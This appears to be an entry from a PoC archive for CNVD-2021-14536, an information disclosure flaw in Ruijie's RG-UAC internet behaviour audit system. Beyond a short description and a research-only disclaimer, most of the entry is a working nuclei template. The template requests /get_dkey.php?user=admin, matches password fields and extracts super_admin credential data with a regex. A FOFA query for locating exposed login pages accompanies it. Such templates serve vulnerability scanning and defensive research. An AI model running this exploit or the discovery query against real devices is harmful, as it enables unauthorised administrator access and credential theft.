---
title: 'CNVD-2021-14536: Ruijie RG-UAC Unified Internet Behavior Management Audit System - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ruijie
product: Ruijie RG UAC Unified Internet Behavior Management Audit System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-14536.yaml
biupoc_url: https://poc.biu.life/ti/ySKiJO_uVjw3xsm681LN99knez9tZ9iDC0v1EkqzwHa9EeN0hUOVHCXChG97Zn8oSG_W4DagTzSepo7gxdoPqpO0TGWlPqPJOkZm5li67jCvJAGNLk8IECRi94QqbyBMzW4YbJB9sWYbRbL8UBsRE5TAWNnGmyVewmB_Fxi7
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-14536.yaml
- https://s4e.io/tools/ruijie-rg-uac-unified-internet-behavior-management-audit-system-information-disclosure-cnvd-2021-14536
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-14536.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/Ruijie-RG-UAC-Information-Disclosure-CNVD-2021-14536.json
- https://askding.github.io/Kali/Exploit/Ruijie-RG-UAC.html
- https://zhuanlan.zhihu.com/p/355484418
- https://www.cnblogs.com/gloves7/p/17613158.html
- https://blog.aabyss.cn/post-117.html
- https://github.com/S1xHcL/CNVD-2021-14536/blob/master/RG_UAC_admin_passwd.py
- https://axingde.github.io/2021/04/05/%E9%94%90%E6%8D%B7RG-UAC%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-14536/
- https://avd.aliyun.com/detail?id=AVD-2021-698963
---

# CNVD-2021-14536: Ruijie RG-UAC Unified Internet Behavior Management Audit System - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ySKiJO_uVjw3xsm681LN99knez9tZ9iDC0v1EkqzwHa9EeN0hUOVHCXChG97Zn8oSG_W4DagTzSepo7gxdoPqpO0TGWlPqPJOkZm5li67jCvJAGNLk8IECRi94QqbyBMzW4YbJB9sWYbRbL8UBsRE5TAWNnGmyVewmB_Fxi7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie RG UAC Unified Internet Behavior Management Audit System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie RG-UAC Unified Internet Behavior Management Audit System is susceptible to information disclosure. Attackers could obtain user accounts and passwords by reviewing the source code of web pages, resulting in the leakage of administrator user authentication information.

## PoC

```yaml
id: CNVD-2021-14536

info:
  name: Ruijie RG-UAC Unified Internet Behavior Management Audit System - Information Disclosure
  author: daffainfo
  severity: high
  description: Ruijie RG-UAC Unified Internet Behavior Management Audit System is susceptible to information disclosure. Attackers could obtain user accounts and passwords by reviewing the source code of web pages, resulting in the leakage of administrator user authentication information.
  reference:
    - https://www.adminxe.com/2163.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:h:ruijie:rg-uac:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    fofa-query: title="RG-UAC登录页面"
    product: rg-uac
    vendor: ruijie
  tags: cnvd2021,cnvd,ruijie,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/get_dkey.php?user=admin"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"pre_define"'
          - '"auth_method"'
          - '"name"'
          - '"password"'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '"role":"super_admin",(["a-z:,0-9]+),"lastpwdtime":'
# digest: 4a0a00473045022100eabd17a9c4990e459c28716ef88f8217037277a9af1dbf29e1623c42987a69510220103e4485ece6a483f35f00e41d4e086a1bdf5fe5c978cfdbf37ec7846d74ec6b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-14536-ruijie-rg-uac-unified-internet-behavior-management-audit-system-informatio.yaml`](../../pocs/2025/2025_cnvd-2021-14536-ruijie-rg-uac-unified-internet-behavior-management-audit-system-informatio.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-14536.yaml
- https://s4e.io/tools/ruijie-rg-uac-unified-internet-behavior-management-audit-system-information-disclosure-cnvd-2021-14536
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-14536.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/Ruijie-RG-UAC-Information-Disclosure-CNVD-2021-14536.json
- https://askding.github.io/Kali/Exploit/Ruijie-RG-UAC.html
- https://zhuanlan.zhihu.com/p/355484418
- https://www.cnblogs.com/gloves7/p/17613158.html
- https://blog.aabyss.cn/post-117.html
- https://github.com/S1xHcL/CNVD-2021-14536/blob/master/RG_UAC_admin_passwd.py
- https://axingde.github.io/2021/04/05/%E9%94%90%E6%8D%B7RG-UAC%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-14536/
- https://avd.aliyun.com/detail?id=AVD-2021-698963
